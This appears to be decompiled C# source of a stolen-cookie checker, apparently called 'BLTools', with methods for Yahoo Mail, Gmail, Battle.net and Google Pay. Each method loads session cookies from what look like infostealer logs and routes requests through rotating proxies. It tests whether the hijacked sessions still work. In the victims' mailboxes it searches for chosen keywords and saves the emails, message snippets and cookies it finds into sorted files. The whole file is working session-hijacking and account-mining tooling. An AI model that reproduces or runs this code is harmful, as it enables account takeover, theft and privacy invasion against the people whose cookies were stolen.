													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("A1") && !httpRequest.Cookies.ContainsKey("A1S") && !httpRequest.Cookies.ContainsKey("A3") && !httpRequest.Cookies.ContainsKey("GUC"))
						{
							result = "false";
							break;
						}
						httpRequest.AllowAutoRedirect = true;
						string[] separator = new string[]
						{
							";"
						};
						string[] array4 = MainWindow.searchQ2.Split(separator, StringSplitOptions.RemoveEmptyEntries);
						string text3 = string.Empty;
						text3 = httpRequest.Get("https://mail.yahoo.com/", null).ToString();
						if (text3.Contains("\"selectedMailbox\":") || text3.Contains("\"mailWssid\":\"") || text3.Contains("<div class=\"card-desc\">"))
						{
							string text4 = this.resfold + "\\Yahoo";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string text5 = this.resfold + "\\Yahoo Cookies";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text5))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text5);
							}
							string latters = string.Empty;
							string email = string.Empty;
							if (text3.Contains("\"selectedMailbox\":") || text3.Contains("\"mailWssid\":\""))
							{
								string text6 = string.Empty;
								if (text3.Contains("\"mailWssid\":\""))
								{
									text6 = MainWindow.Pars(text3, "\"mailWssid\":\"", "\"", 0);
									text6 = text6.Replace("\\u002F", "%2F");
								}
								string strSource = string.Empty;
								if (text3.Contains("\"selectedMailbox\":"))
								{
									strSource = MainWindow.Pars(text3, "\"selectedMailbox\":", "}", 0);
								}
								if (text3.Contains("\"email\":\""))
								{
									email = MainWindow.Pars(strSource, "\"email\":\"", "\"", 0);
								}
								string text7 = string.Empty;
								if (text3.Contains("\"id\":\""))
								{
									text7 = MainWindow.Pars(strSource, "\"id\":\"", "\"", 0);
								}
								for (int i = 0; i < array4.Length; i++)
								{
									httpRequest.AddHeader("Accept", "*/*");
									text3 = httpRequest.Get(string.Concat(new string[]
									{
										"https://mail.yahoo.com/psearch/v3/srp?&multipart=true&appid=YMailNorrin&wssid=",
										text6,
										"&clientId=mailsearch&timezone=Europe%2FMoscow&allowGoogleDocs=1&ymreqid=f17d70a6-5ce0-3244-1c54-cd0005018100&timeout=60000&mailboxid=",
										text7,
										"&mailboxId=",
										text7,
										"&mailboxemail=test%40yahoo.com&mailboxtype=FREE&sortOrder=date_desc&brandId=&mimeType=&expand=MAIN%2CPEOPLE%2CPLA&limit=500&threads=true&accountemail=smtp%3Atest%40yahoo.com&sourceTag=yahoo_mail_nextgen_search_pla&ui=1&device=desktop&ac=1&market=en-US&query=\"",
										array4[i],
										"\"&order=time"
									}), null).ToString();
									string text8 = string.Empty;
									string[] array5 = Regex.Unescape(text3 ?? "").Substrings("\"subject\":\"", "\"", StringComparison.Ordinal);
									string[] array6 = Regex.Unescape(text3 ?? "").Substrings("\"snippet\":\"", "\"", StringComparison.Ordinal);
									if (array5.Length != 0)
									{
										for (int j = 0; j < array5.Length; j++)
										{
											text8 = string.Concat(new string[]
											{
												text8,
												"Title: ",
												array5[j],
												"\r\nMessage: ",
												array6[j],
												"\r\n\r\n"
											});
										}
									}
									string text9;
									if (text3.Contains("\"fromList\":[{\"id\":\""))
									{
										string[] array7 = text3.Substrings("\"fromList\":[{\"id\":\"", "\"", StringComparison.Ordinal);
										text9 = array7.Length.ToString();
									}
									else
									{
										text9 = "0";
									}
									if (text9 != "0")
									{
										latters = string.Concat(new string[]
										{
											latters,
											"[",
											text9,
											" ",
											array4[i],
											"] | "
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\",
											array4[i]
										})))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(string.Concat(new string[]
											{
												this.PathToFolder,
												"\\",
												text4,
												"\\",
												array4[i]
											}));
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\",
											array4[i],
											"\\[",
											text9,
											" ",
											array4[i],
											"] [",
											email,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nEmail: ",
											email,
											"\r\n",
											latters,
											"\r\n-----Text Messages-----\r\n",
											text8,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text5,
											"\\",
											array4[i]
										})))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(string.Concat(new string[]
											{
												this.PathToFolder,
												"\\",
												text5,
												"\\",
												array4[i]
											}));
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text5,
											"\\",
											array4[i],
											"\\[",
											text9,
											" ",
											array4[i],
											"] [",
											email,
											"].txt"
										}), text);
									}
								}
							}
							else
							{
								email = MainWindow.Pars(text3, "<div class=\"card-desc\">", "</div>", 0);
							}
							if (this.soft)
							{
								if (latters == "")
								{
									Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text5,
										"\\[0] [",
										email,
										"].txt"
									}), text);
								}
								else
								{
									base.Dispatcher.Invoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[Yahoo] : Email: ",
											email,
											" | ",
											latters,
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.yahoo_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\",
											latters.Replace(" | ", " "),
											"[",
											email,
											"] ",
											folder
										}));
										string text10 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\",
											latters.Replace(" | ", " "),
											"[",
											email,
											"] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text10))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text10);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text10,
											"\\",
											latters.Replace(" | ", " "),
											"[",
											email,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nEmail: ",
											email,
											"\r\n",
											latters,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\AllFound"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\AllFound");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\AllFound\\",
										latters.Replace(" | ", " "),
										"[",
										email,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										email,
										"\r\n",
										latters,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Found.txt", string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										email,
										"\r\n",
										latters,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text5,
										"\\",
										latters.Replace(" | ", " "),
										"[",
										email,
										"].txt"
									}), text);
								}
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.yahooCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000030 RID: 48 RVA: 0x000285B8 File Offset: 0x000267B8
		private string GmailChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:96.0) Gecko/20100101 Firefox/96.0";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains(".google.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.gmail_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("SAPISID") && !httpRequest.Cookies.ContainsKey("__Secure-1PAPISID") && !httpRequest.Cookies.ContainsKey("__Secure-3PAPISID"))
						{
							result = "false";
							break;
						}
						httpRequest.AllowAutoRedirect = true;
						string[] separator = new string[]
						{
							";"
						};
						string[] array4 = MainWindow.searchQ.Split(separator, StringSplitOptions.RemoveEmptyEntries);
						string text3 = string.Empty;
						text3 = httpRequest.Get("https://ogs.google.com/u/0/widget/account", null).ToString();
						if (text3.Contains("/?authuser\\u003d"))
						{
							string text4 = this.resfold + "\\Gmail";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string text5 = this.resfold + "\\Gmail Cookies";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text5))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text5);
							}
							string latters = string.Empty;
							string[] array5 = text3.Substrings("/?authuser\\u003d", "\"", StringComparison.Ordinal);
							string strSource = string.Empty;
							string str = string.Empty;
							string email = string.Empty;
							string value = string.Empty;
							if (array5.Length != 0)
							{
								MethodInvoker <>9__1;
								for (int i = 0; i < array5.Length; i++)
								{
									latters = string.Empty;
									text3 = httpRequest.Get("https://mail.google.com/mail/u/" + array5[i] + "/?sw=2", null).ToString();
									if (text3.Contains("var GLOBALS=[") && text3.Contains("\"/mail/u/" + array5[i] + "\",50,\"") && text3.Contains("\"sdpc\",\""))
									{
										strSource = MainWindow.Pars(text3, "var GLOBALS=[", "]", 0);
										str = MainWindow.Pars(strSource, "\"/mail/u/" + array5[i] + "\",50,\"", "\"", 0);
										email = MainWindow.Pars(strSource, "\"" + str + "\",\"", "\"", 0);
										value = MainWindow.Pars(text3, "\"sdpc\",\"", "\"", 0);
										for (int j = 0; j < array4.Length; j++)
										{
											httpRequest.AddHeader("x-framework-xsrf-token", value);
											httpRequest.AddHeader("x-gmail-btai", "{\"3\":{\"6\":0,\"10\":1,\"13\":1,\"15\":0,\"16\":1,\"17\":1,\"18\":0,\"19\":1,\"22\":1,\"23\":1,\"24\":1,\"25\":1,\"26\":1,\"27\":1,\"28\":1,\"29\":0,\"30\":1,\"31\":1,\"32\":1,\"33\":1,\"34\":1,\"35\":0,\"36\":1,\"37\":\"ru\",\"38\":\"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:96.0) Gecko/20100101 Firefox/96.0\",\"39\":1,\"40\":0,\"41\":25,\"43\":0,\"44\":1,\"45\":0,\"46\":1,\"47\":1,\"48\":1,\"49\":1,\"50\":1,\"52\":1,\"53\":1,\"54\":0,\"55\":1,\"56\":1,\"57\":0,\"58\":0,\"60\":0,\"61\":0,\"62\":0,\"63\":0,\"64\":0},\"5\":\"" + str + "\",\"7\":25,\"8\":\"gmail.pinto-server_20220203.06_p1\",\"9\":1,\"10\":5,\"11\":\"\",\"12\":1,\"13\":\"+03:00\",\"14\":1,\"16\":2,\"17\":\"\",\"18\":\"\",\"19\":\"1\",\"21\":\"1\"}");
											text3 = httpRequest.Post("https://mail.google.com/sync/u/" + array5[i] + "/i/bv?hl=ru&c=0", "{\"1\":{\"1\":79,\"2\":51,\"4\":\"" + array4[j] + "\",\"5\":{\"5\":0,\"12\":\"1\",\"13\":10800000,\"24\":0,\"25\":0},\"6\":\"itemlist-ViewType(79)-6\",\"7\":1,\"8\":2000,\"10\":0,\"14\":1,\"16\":{\"1\":1,\"2\":0,\"3\":0,\"7\":1,\"8\":\"\",\"10\":0},\"19\":1,\"22\":0,\"23\":1,\"24\":0},\"3\":{\"1\":\"0\",\"2\":5,\"5\":1,\"6\":1,\"7\":1}}", "application/json").ToString();
											string text6 = string.Empty;
											string[] array6 = Regex.Unescape(text3 ?? "").Substrings("{\"1\":{\"1\":\"", "\"", StringComparison.Ordinal);
											string[] array7 = Regex.Unescape(text3 ?? "").Substrings("\",\"2\":\"", "\"", StringComparison.Ordinal);
											if (array6.Length != 0)
											{
												for (int k = 0; k < array6.Length; k++)
												{
													text6 = string.Concat(new string[]
													{
														text6,
														"Title: ",
														array6[k],
														"\r\nMessage: ",
														array7[k],
														"\r\n\r\n"
													});
												}
											}
											string text7;
											if (text3.Contains("\"2\":{\"1\":1,\"2\":\""))
											{
												string[] array8 = text3.Substrings("\"2\":{\"1\":1,\"2\":\"", "\"", StringComparison.Ordinal);
												text7 = array8.Length.ToString();
											}
											else
											{
												text7 = "0";
											}
											if (text7 != "0")
											{
												latters = string.Concat(new string[]
												{
													latters,
													"[",
													text7,
													" ",
													array4[j],
													"] | "
												});
												if (!Alphaleonis.Win32.Filesystem.Directory.Exists(string.Concat(new string[]
												{
													this.PathToFolder,
													"\\",
													text4,
													"\\",
													array4[j]
												})))
												{
													Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(string.Concat(new string[]
													{
														this.PathToFolder,
														"\\",
														text4,
														"\\",
														array4[j]
													}));
												}
												Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
												{
													this.PathToFolder,
													"\\",
													text4,
													"\\",
													array4[j],
													"\\[",
													text7,
													" ",
													array4[j],
													"] [",
													email,
													"].txt"
												}), string.Concat(new string[]
												{
													link,
													"\r\nEmail: ",
													email,
													"\r\n",
													latters,
													"\r\n-----Text Messages-----\r\n",
													text6,
													"\r\n---------------------------\r\n",
													text,
													"---------------------------\r\n\r\n"
												}));
												if (!Alphaleonis.Win32.Filesystem.Directory.Exists(string.Concat(new string[]
												{
													this.PathToFolder,
													"\\",
													text5,
													"\\",
													array4[j]
												})))
												{
													Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(string.Concat(new string[]
													{
														this.PathToFolder,
														"\\",
														text5,
														"\\",
														array4[j]
													}));
												}
												Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
												{
													this.PathToFolder,
													"\\",
													text5,
													"\\",
													array4[j],
													"\\[",
													text7,
													" ",
													array4[j],
													"] [",
													email,
													"].txt"
												}), text);
											}
										}
										if (this.soft)
										{
											if (latters == "")
											{
												Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
												{
													this.PathToFolder,
													"\\",
													text5,
													"\\[0] [",
													email,
													"].txt"
												}), text);
											}
											else
											{
												Dispatcher dispatcher = base.Dispatcher;
												MethodInvoker method;
												if ((method = <>9__1) == null)
												{
													method = (<>9__1 = delegate()
													{
														System.Windows.Controls.TextBox textBox = this.textBox11;
														textBox.Text = string.Concat(new string[]
														{
															textBox.Text,
															"[Gmail] : Email: ",
															email,
															" | ",
															latters,
															"\r\n"
														});
													});
												}
												dispatcher.Invoke(method, Array.Empty<object>());
												if (MainWindow.gmail_sfl)
												{
													this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
													{
														this.PathToFolder,
														"\\",
														text4,
														"\\[BLTools] Full Logs\\",
														latters.Replace(" | ", " "),
														"[",
														email,
														"] ",
														folder
													}));
													string text8 = string.Concat(new string[]
													{
														this.PathToFolder,
														"\\",
														text4,
														"\\[BLTools] Full Logs\\",
														latters.Replace(" | ", " "),
														"[",
														email,
														"] ",
														folder,
														"\\[BLTools] CheCkeR"
													});
													if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text8))
													{
														Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text8);
													}
													Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
													{
														text8,
														"\\",
														latters.Replace(" | ", " "),
														"[",
														email,
														"].txt"
													}), string.Concat(new string[]
													{
														link,
														"\r\nEmail: ",
														email,
														"\r\n",
														latters,
														"\r\n---------------------------\r\n",
														text,
														"---------------------------\r\n\r\n"
													}));
												}
												if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\AllFound"))
												{
													Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\AllFound");
												}
												Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
												{
													this.PathToFolder,
													"\\",
													text4,
													"\\AllFound\\",
													latters.Replace(" | ", " "),
													"[",
													email,
													"].txt"
												}), string.Concat(new string[]
												{
													link,
													"\r\nEmail: ",
													email,
													"\r\n",
													latters,
													"\r\n---------------------------\r\n",
													text,
													"---------------------------\r\n\r\n"
												}));
												Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Found.txt", string.Concat(new string[]
												{
													link,
													"\r\nEmail: ",
													email,
													"\r\n",
													latters,
													"\r\n---------------------------\r\n",
													text,
													"---------------------------\r\n\r\n"
												}));
												Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
												{
													this.PathToFolder,
													"\\",
													text5,
													"\\",
													latters.Replace(" | ", " "),
													"[",
													email,
													"].txt"
												}), text);
											}
										}
									}
								}
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.gmailCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000031 RID: 49 RVA: 0x00029638 File Offset: 0x00027838
		private string BattleChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			string result;
			try
			{
				using (new WebClient())
				{
					string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
					if (this.ck)
					{
						source = (from x in source
						select x + "\t").ToArray<string>();
					}
					Dictionary<string, string> dictionary = new Dictionary<string, string>();
					string text = string.Empty;
					if (this.soft)
					{
						foreach (string text2 in source.Distinct<string>())
						{
							if (!text2.Contains(":\\") && !text2.Contains(".txt"))
							{
								try
								{
									if (text2.Split(new char[]
									{
										'\t'
									})[0].Contains("battle.net") && !dictionary.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										dictionary.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										text = string.Concat(new string[]
										{
											text,
											text2.Split(new char[]
											{
												'\t'
											})[0],
											"\t",
											text2.Split(new char[]
											{
												'\t'
											})[1],
											"\t",
											text2.Split(new char[]
											{
												'\t'
											})[2],
											"\t",
											text2.Split(new char[]
											{
												'\t'
											})[3],
											"\t",
											text2.Split(new char[]
											{
												'\t'
											})[4],
											"\t",
											text2.Split(new char[]
											{
												'\t'
											})[5],
											"\t",
											text2.Split(new char[]
											{
												'\t'
											})[6],
											"\r\n"
										});
									}
								}
								catch (Exception)
								{
								}
							}
						}
					}
					if (dictionary.ContainsKey("bnet.extra") || dictionary.ContainsKey("auth.permit") || dictionary.ContainsKey("BA-tassadar"))
					{
						CookieContainer cookieContainer = new CookieContainer();
						foreach (KeyValuePair<string, string> keyValuePair in dictionary)
						{
							cookieContainer.Add(new Cookie(keyValuePair.Key, keyValuePair.Value, "/", "battle.net"));
						}
						Uri requestUri = new Uri("https://account.blizzard.com/oauth2/authorization/account-settings?ref=/transactions");
						HttpWebRequest httpWebRequest = (HttpWebRequest)WebRequest.Create(requestUri);
						httpWebRequest.CookieContainer = cookieContainer;
						httpWebRequest.AllowAutoRedirect = true;
						httpWebRequest.MaximumAutomaticRedirections = 10;
						httpWebRequest.Accept = "*/*";
						httpWebRequest.KeepAlive = true;
						httpWebRequest.Headers.Set(HttpRequestHeader.AcceptEncoding, "gzip, deflate");
						httpWebRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:96.0) Gecko/20100101 Firefox/96.0";
						HttpWebResponse httpWebResponse = (HttpWebResponse)httpWebRequest.GetResponse();
						Stream responseStream = httpWebResponse.GetResponseStream();
						StreamReader streamReader = new StreamReader(responseStream, Encoding.UTF8);
						string htmlCode = streamReader.ReadToEnd();
						httpWebRequest = (HttpWebRequest)WebRequest.Create("https://account.battle.net/api/");
						httpWebResponse = (HttpWebResponse)httpWebRequest.GetResponse();
						responseStream = httpWebResponse.GetResponseStream();
						streamReader = new StreamReader(responseStream, Encoding.UTF8);
						htmlCode = streamReader.ReadToEnd();
						base.Dispatcher.Invoke(new MethodInvoker(delegate()
						{
							System.Windows.Controls.TextBox textBox = this.textBox11;
							textBox.Text = textBox.Text + htmlCode + "\r\n";
						}), Array.Empty<object>());
						if (htmlCode.Contains("/cp-ui/passport/logout"))
						{
							string str = this.resfold + "\\BattleNet";
							if (Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + str))
							{
							}
							base.Dispatcher.Invoke(new MethodInvoker(delegate()
							{
								System.Windows.Controls.TextBox textBox = this.textBox11;
								textBox.Text += "GOOD\r\n";
							}), Array.Empty<object>());
							this.cookiesCounter++;
							this.valideCounter++;
							result = "true";
						}
						else
						{
							this.cookiesCounter++;
							result = "false";
						}
					}
					else
					{
						result = "false";
					}
				}
			}
			catch (Exception ex)
			{
				Exception ex3;
				Exception ex2 = ex3;
				Exception ex = ex2;
				base.Dispatcher.Invoke(new MethodInvoker(delegate()
				{
					System.Windows.Controls.TextBox textBox = this.textBox11;
					textBox.Text = textBox.Text + ex.ToString() + "\r\n";
				}), Array.Empty<object>());
				result = "false";
			}
			return result;
		}

		// Token: 0x06000032 RID: 50 RVA: 0x00029B60 File Offset: 0x00027D60
		private string GpayChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:96.0) Gecko/20100101 Firefox/96.0";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains(".google.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.gpay_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("SAPISID") && !httpRequest.Cookies.ContainsKey("__Secure-1PAPISID") && !httpRequest.Cookies.ContainsKey("__Secure-3PAPISID"))
						{
							result = "false";
							break;
						}
